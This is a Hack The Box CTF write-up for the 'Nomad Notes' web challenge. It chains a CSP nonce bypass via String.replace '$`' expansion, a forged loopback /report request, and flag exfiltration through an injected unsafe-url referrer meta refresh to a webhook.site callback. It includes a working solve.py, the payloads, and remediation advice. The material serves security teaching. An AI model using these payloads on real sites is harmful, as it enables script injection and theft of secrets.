# Nomad Notes — Hack The Box Web Challenge Writeup

> **Author:** [tac3t](https://github.com/tac3t)
> **Challenge:** [Nomad Notes](https://app.hackthebox.com/challenges/Nomad%20Notes) — Hack The Box, Web, Medium
> **Flag:** `HTB{WH3N_N0NC3S_W4ND3R_TH3_R3F_W1LL_SCR34M}`

---

## TL;DR

Nomad Notes is a postcard generator with a strict nonce-based CSP and a Puppeteer bot that "reviews" postcards. The flag is never rendered in a normal page — it only appears as a query parameter when the bot makes an internal, privileged visit to `/destinations`.

The full chain is three bugs:

1. **CSP nonce bypass via replacement-string expansion.** The custom template renderer calls `String.replace(placeholder, value)` with attacker-controlled replacement strings. JavaScript interprets `` $` `` in a replacement string as "insert the text before the match". `escape()` does not touch `` ` `` or `$`, so a crafted `secret` closes the string literal inside an existing nonce-trusted `<script>` and appends attacker code. The injection rides the valid nonce, so the CSP never notices.

2. **Forged privileged `/report` request.** The `/report` handler has an internal-only branch: if the request comes from loopback, carries a matching `Origin`, and has any `x-carta-auth-key` header (presence only — the value is never validated), the bot visits `/destinations?name=<header value>&flag=<FLAG>`. Because the bot's page runs on the same origin, its `fetch()` is loopback, gets the correct `Origin` from Chrome automatically, and can set the header to an arbitrary value. All three checks are satisfied.

3. **Flag exfiltration via Referer.** `/destinations` reflects `?name=` unescaped. The attacker-controlled header value is reflected there together with `&flag=<FLAG>` in the URL. Injecting `<meta name="referrer" content="unsafe-url">` plus a `<meta http-equiv="refresh">` to an external listener makes Chrome navigate out and send the complete privileged URL — flag included — in the `Referer` header.

Result:

```
Referer: http://localhost:3000/destinations?name=...&flag=HTB%7BWH3N_N0NC3S_W4ND3R_TH3_R3F_W1LL_SCR34M%7D
```

---

## 1. Reconnaissance

The challenge ships the full source. The important files:

| File | Purpose |
| --- | --- |
| `challenge/app.js` | Express setup + CSP middleware |
| `challenge/routes/routes.js` | Route table |
| `challenge/controllers/controllers.js` | Page handlers, flag loading, `/report` |
| `challenge/utils/utils.js` | `escape()`, `renderTemplate()`, nonce, loopback check |
| `challenge/bot/bot.js` | Puppeteer bot |
| `challenge/views/*.html` | Hand-rolled templates |
| `Dockerfile` | Copies `challenge/flag.txt` to `/app/flag.txt` |

Routes:

```
GET  /              -> index page
GET  /postcard      -> rendered postcard (query: recipient, sender, message, secret)
GET  /destinations  -> destinations page (query: name)
POST /report        -> asks the bot to visit a path
```

Every dynamic response gets a fresh nonce and a very strict CSP (`challenge/app.js:12-19`):

```
default-src 'none';
connect-src 'self';
script-src 'nonce-<random 24 bytes base64url>';
style-src 'self';
img-src 'self';
frame-src 'none';
object-src 'none';
base-uri 'none';
form-action 'self';
frame-ancestors 'none';
require-trusted-types-for 'script';
```

The flag is read once at startup (`challenge/controllers/controllers.js:7`) and is used in exactly one place — the privileged branch of `/report` (`controllers.js:61-63`). It is never written into a normal page, so the whole challenge is about reaching that branch and leaking the URL it creates.

## 2. The bot and the privileged branch

`challenge/controllers/controllers.js:57-68`:

```js
const report = (req, res) => {
    const { path = `http://${HOST}:${PORT}/` } = req.body;
    const headers = req.headers;

    if (isLoopback(req.socket.remoteAddress) && isAllowedOrigin(headers.origin) && headers['x-carta-auth-key']) {
        botVisit(`http://${HOST}:${PORT}/destinations?name=${encodeURIComponent(headers['x-carta-auth-key'])}&flag=${encodeURIComponent(FLAG)}`);
    } else {
        botVisit(`http://${HOST}:${PORT}/${path}`);
    }

    res.redirect(/* success postcard */);
};
```

Helpers (`challenge/utils/utils.js:28-30`, `controllers.js:12-18`):

```js
function isLoopback(addr) {
  return addr === '127.0.0.1' || addr === '::1';
}

const isAllowedOrigin = (origin) => {
    try {
        return new URL(origin).origin === APP_ORIGIN;   // http://localhost:3000
    } catch {
        return false;
    }
};
```

And the bot (`challenge/bot/bot.js:6-30`) launches Chromium, `page.goto(url)`, waits 4 seconds, and closes it. `botVisit()` is called without `await`, so each visit is a fresh, independent browser process.

Observations:

- The check is **presence-only**. `headers['x-carta-auth-key']` just has to be truthy; there is no shared secret compared. The value is then reflected into the `name` parameter of the privileged destinations URL — so the attacker controls the HTML rendered in the visit that contains the flag.
- The privileged branch is reachable only from loopback. The bot itself runs inside the same container and browses `http://localhost:3000`, so whatever the bot requests is loopback.
- Only `req.socket.remoteAddress` is trusted, not a proxy-aware client IP.

In the deployed challenge we observed `HOST=localhost`, `PORT=3000` (the public port was NAT-ed): every bot navigation, and later the leaked Referer, showed `http://localhost:3000`.

## 3. Bug #1 — CSP nonce bypass via replacement-string expansion

### The renderer

`challenge/utils/utils.js:3-19`:

```js
function escape(str) {
  return str.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;")
            .replace(/"/g, "&quot;").replace(/'/g, "&#39;");
}

function renderTemplate(template, data) {
  for (const key in data) {
    const value = data[key];
    const lines = template.split('\n').map(line => {
      if (line.includes(`{{ ${key} }}`)) {
        return line.replace(`{{ ${key} }}`, value);   // <-- string replacement
      }
      return line;
    });
    template = lines.join('\n');
  }
  return template;
}
```

`String.prototype.replace` treats the replacement **string** specially. These sequences are expanded:

| Pattern | Meaning |
| --- | --- |
| `$$` | a literal `$` |
| `$&` | the matched substring |
| `` $` `` | everything **before** the match in the string |
| `$'` | everything **after** the match |
| `$n` / `$<name>` | capture groups |

`escape()` neutralizes `& < > " '`, but **not** backticks or the dollar sign. So `` $` `` survives escaping and is expanded by the renderer.

### The injection point

`challenge/views/postcard.html:13`:

```html
<script nonce={{ nonce }}>let secret = "{{ secret }}";</script>
```

The nonce placeholder is substituted first (safe random base64url). Then `{{ secret }}` is replaced by `escape(secret)` — and that replacement string is processed for `$` patterns.

Send:

```
secret = $`;CODE//
```

After `escape()` (which leaves it unchanged) and the replacement expansion, the rendered line becomes:

```html
<script nonce=AbC123>let secret = "  <script nonce=AbC123>let secret = ";CODE//";</script>
```

What the browser parses:

- The script element is the original nonce-trusted element. `nonce=AbC123` matches the CSP header, so it is allowed to execute.
- The duplicated prefix (inserted by `` $` ``) ends with `"`, which **closes the JS string literal** started by `let secret = "`.
- `CODE` is now ordinary JavaScript statements in the same trusted script.
- The trailing `//` comments out the template's leftover `";` before `</script>`.

Everything inside the first string literal — including the literal text `<script nonce=AbC123>` — is inert to the HTML parser (the tokenizer stays in script data state; only `</script`, `<!--`, etc. matter) and valid inside a JS string.

Minimal proof of execution (`secret=$`;alert(1)//`), verified against the live instance:

```html
<script nonce=g5az6LNZ9S5CQq0xc-o06CDyxH9b1YNI>let secret = "  <script nonce=g5az6LNZ9S5CQq0xc-o06CDyxH9b1YNI>let secret = ";alert(1)//";</script>
```

This is not the usual "guess the nonce" bypass. No nonce is stolen or predicted: the attacker injects *inside an element that already carries a valid nonce*. CSP and `require-trusted-types-for 'script'` cannot help, because the page itself is emitting the attacker's code with a trusted marker.

Note: any injected JS must avoid raw `& < > " '` (they are escaped) and any accidental `$` replacement pattern. The exploit uses backtick template literals and `\xNN` escapes so the source survives `escape()` and evaluates to the intended runtime strings.

## 4. Bug #2 — Forging the privileged `/report` request

The injected JS runs on the bot's page, which is `http://localhost:3000`. A same-origin `fetch()` from that page satisfies every condition in the privileged branch:

| Check | How it is satisfied |
| --- | --- |
| `isLoopback(req.socket.remoteAddress)` | The bot's Chromium runs inside the container and connects to `localhost` — the request arrives over the loopback interface. |
| `isAllowedOrigin(headers.origin)` | Chrome automatically adds `Origin: http://localhost:3000` to the POST; `APP_ORIGIN` is exactly `http://localhost:3000`. |
| `headers['x-carta-auth-key']` | The attacker's own `fetch()` sets this header to any value; only presence is checked. |

Injected code:

```js
fetch(`/report`, {
  method: `POST`,
  headers: {
    [`x-carta-auth-key`]: STAGE2,                                  // reflected as ?name=
    [`content-type`]: `application/x-www-form-urlencoded`
  },
  body: `path=destinations`
})
```

The `content-type` header is essential. `express.urlencoded({ extended: true })` only parses bodies with that media type, and in Express 5 `req.body` stays `undefined` otherwise. The handler then evaluates `const { path } = req.body` before the branch check and throws — a 500, and no bot visit at all. Verified against the live instance:

| Request to `/report` | Result |
| --- | --- |
| no body, no Content-Type | `500` |
| `Content-Type: text/plain` with `path=...` | `500` |
| `Content-Type: application/x-www-form-urlencoded` (even empty) | `302` |

### Where the flag enters the picture

The privileged branch builds:

```
http://localhost:3000/destinations?name=<url-encoded STAGE2>&flag=<url-encoded FLAG>
```

and the server's own bot visits it. The flag is now a query parameter in a page the attacker partially controls through `name`.

## 5. Bug #3 — Unescaped reflection and the Referer leak

`/destinations` uses the same renderer but does **not** escape the input (`challenge/controllers/controllers.js:48-55`):

```js
const destinations = (req, res) => {
    const { name = 'Explorer' } = req.query;
    const data = { name };
    const template = fs.readFileSync(path.join(VIEWS_DIR, 'destinations.html'), 'utf-8');
    res.send(renderTemplate(template, data));
};
```

`name` is reflected raw into the `<title>` (`destinations.html:7`) and the `<h1>` (`destinations.html:18`). That gives HTML injection on the privileged visit.

The CSP is strict, but it does not stop this leak:

- `default-src 'none'` / `connect-src 'self'` / `img-src 'self'` do not govern top-level navigation.
- There is no `navigate-to` directive. `form-action 'self'` only restricts forms.
- `frame-src 'none'` blocks iframes but a full-page navigation is not a frame.

Stage 2 payload:

```html
</title><meta name="referrer" content="unsafe-url">
<meta http-equiv="refresh" content="0;url=https://<CALLBACK>/flagleak">
```

`</title>` breaks out of the title element, which is in `<head>`, so the injected `<meta>` tags are honored. The meta refresh navigates the top-level page to the attacker's listener.

The critical complement is the referrer policy. Chrome's default for cross-origin navigations is `strict-origin-when-cross-origin`, which sends only `http://localhost:3000/` (confirmed during testing). The injected `<meta name="referrer" content="unsafe-url">` forces Chrome to send the **full URL**, including the query string. Since the privileged URL is:

```
http://localhost:3000/destinations?name=<stage2>&flag=HTB%7B...%7D
```

the attacker's listener receives the flag in the `Referer` header:

```
Referer: http://localhost:3000/destinations?name=%3C%2Ftitle%3E...&flag=HTB%7BWH3N_N0NC3S_W4ND3R_TH3_R3F_W1LL_SCR34M%7D
```

Decoded:

```
HTB{WH3N_N0NC3S_W4ND3R_TH3_R3F_W1LL_SCR34M}
```

## 6. Full exploit chain

```
Attacker
   │  POST /report  (path = postcard?secret=<stage1>)
   ▼
Server (public request, not loopback)
   │  else-branch botVisit:  http://localhost:3000/postcard?secret=<stage1>
   ▼
Bot A (Chromium, inside the container)
   │  loads the postcard; the replacement-string payload executes inside the
   │  CSP-nonce'd script
   ▼
fetch("/report", { POST, Origin: http://localhost:3000 (automatic),
                   x-carta-auth-key: <stage2>,
                   Content-Type: application/x-www-form-urlencoded })
   │  loopback ✓   Origin ✓   header present ✓
   ▼
Server privileged branch
   │  botVisit:  http://localhost:3000/destinations?name=<stage2>&flag=<FLAG>
   ▼
Bot B (Chromium, inside the container)
   │  loads destinations; stage2 HTML is reflected unescaped
   ▼
<meta name="referrer" content="unsafe-url">
<meta http-equiv="refresh" content="0;url=https://<CALLBACK>/flagleak">
   │  top-level navigation, full-URL Referer
   ▼
Attacker listener — flag in the Referer header
```

Two separate browsers are involved: Bot A is the initial visit we trigger from outside; Bot B is launched by the server when Bot A's `fetch()` hits the privileged branch.

## 7. Reference exploit

`solve.py` (beside this writeup). The important parts:

```python
def js_template_string(s):
    """Runtime string -> JS template-literal source that survives escape()
    and String.replace replacement-pattern expansion."""
    out = []
    for ch in s:
        if ch == "\\": out.append("\\\\")
        elif ch == "`": out.append("\\x60")
        elif ch == "$": out.append("\\x24")
        elif ch == '"': out.append("\\x22")
        elif ch == "'": out.append("\\x27")
        elif ch == "<": out.append("\\x3c")
        elif ch == ">": out.append("\\x3e")
        elif ch == "&": out.append("\\x26")
        else: out.append(ch)
    return "".join(out)


def stage2_payload():
    return ('</title><meta name="referrer" content="unsafe-url">'
            f'<meta http-equiv="refresh" content="0;url={WEBHOOK}">')


def stage1_secret():
    code = ("fetch(`/report`,{method:`POST`,"
            "headers:{[`x-carta-auth-key`]:`" + js_template_string(stage2_payload()) + "`,"
            "[`content-type`]:`application/x-www-form-urlencoded`},"
            "body:`path=destinations`})")
    return "$`;" + code + "//"


def trigger():
    data = urllib.parse.urlencode(
        {"path": "postcard?secret=" + urlencode(stage1_secret())}
    ).encode()
    req = urllib.request.Request(TARGET + "/report", data=data, method="POST")
    urllib.request.urlopen(req, timeout=30)
```

Usage (any callback URL that logs full requests works; the script also polls the webhook.site API if the URL is a webhook.site URL):

```bash
TARGET=http://<challenge-host>:<port> \
WEBHOOK=https://webhook.site/<your-token>/flagleak \
python3 solve.py
```

Verified output against the live instance:

```
[*] /report status: 200
[*] polling webhook.site for the callback...
[+] FLAG: HTB{WH3N_N0NC3S_W4ND3R_TH3_R3F_W1LL_SCR34M}
```

Reproduction notes:

- Any externally reachable HTTP listener works. A listener bound to your HTB VPN IP works only if the challenge container can route to it; in my setup it could not, so I used webhook.site as the callback.
- Create a webhook.site token with `curl -s -X POST https://webhook.site/token -H 'Content-Type: application/json' -d '{}'` and use `https://webhook.site/<uuid>/flagleak`.
- If your callback service does not show headers, look for a request to `/flagleak` and extract `flag=` from its `Referer`.

## 8. Root causes and remediation

| # | Root cause | Fix |
| - | --- | --- |
| 1 | `String.replace()` replacement-string expansion is applied to attacker data; the renderer is context-blind | Use a function replacement: `line.replace(placeholder, () => value)` — this disables `$` expansion. More generally, use a real template engine with auto-escaping, and escape per context (HTML text, attribute, JS string via `JSON.stringify`). Never interpolate user input into an inline `<script>`, nonce'd or not. |
| 2 | Presence-only "authentication" and a reflected internal header; the flag is embedded in a URL the bot visits | Use a real, verifiable credential; never trust a client-supplied header as an authorization boundary; do not reflect it into a privileged URL. Better: don't put the flag in a URL at all — keep it server-side or exchange a single-use code via a POST body. Restrict bot navigation to fixed, internal routes. |
| 3 | Unescaped reflection and URL-borne secrets | Escape `name` (the postcard route already does) and add an explicit `Referrer-Policy: no-referrer` (or `same-origin`) response header. CSP is not an exfiltration control; `navigate-to` is not a substitute. |
| 3a | (contributing) `req.body` is `undefined` without a parsed body type in Express 5 | Make the handler defensive (`const { path } = req.body ?? {}`) and handle unsupported media types explicitly. This is a robustness fix, not the vulnerability itself. |

Defense in depth: keep privileged bot visits behind a fixed allowlist, treat the bot as an untrusted browser and assume any page it visits can be attacker-influenced, and never mix secrets with attacker-controlled URLs.

## 9. References

- [Hack The Box — Nomad Notes](https://app.hackthebox.com/challenges/Nomad%20Notes)
- [MDN — String.prototype.replace (replacement patterns)](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/String/replace#specifying_a_string_as_the_replacement)
- [MDN — Content-Security-Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP)
- [W3C — Referrer Policy](https://www.w3.org/TR/referrer-policy/)
- [Express 5 migration guide (`req.body` changes)](https://expressjs.com/en/guide/migrating-5.html)

---

*Writeup by [tac3t](https://github.com/tac3t). If you publish this while the challenge is still active, consider redacting the flag.*
